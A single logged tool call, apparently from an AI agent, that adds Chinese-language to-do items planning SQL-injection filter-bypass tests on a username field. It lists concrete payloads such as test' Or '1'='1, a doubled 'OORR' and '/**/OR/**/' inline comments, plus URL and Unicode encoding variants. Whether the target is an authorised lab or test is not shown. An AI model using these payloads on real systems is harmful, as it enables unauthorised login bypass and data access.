# Action Call Record

## Action

- Name: adjust_todolist
- Human Readable Thought: 

## Params

```json
{"@action":"adjust_todolist","identifier":"setup_filter_bypass_todos","next_movements":[{"content":"测试大小写混合绕过: username=test' Or '1'='1","id":"bypass_mixed_case","op":"add"},{"content":"测试双写绕过: username=test' OORR '1'='1","id":"bypass_double_write","op":"add"},{"content":"测试URL编码绕过: 对OR关键字进行URL编码","id":"bypass_url_encode","op":"add"},{"content":"测试内联注释绕过: username=test'/**/OR/**/'1'='1","id":"bypass_inline_comment","op":"add"},{"content":"测试Unicode编码绕过","id":"bypass_unicode","op":"add"}]}
```

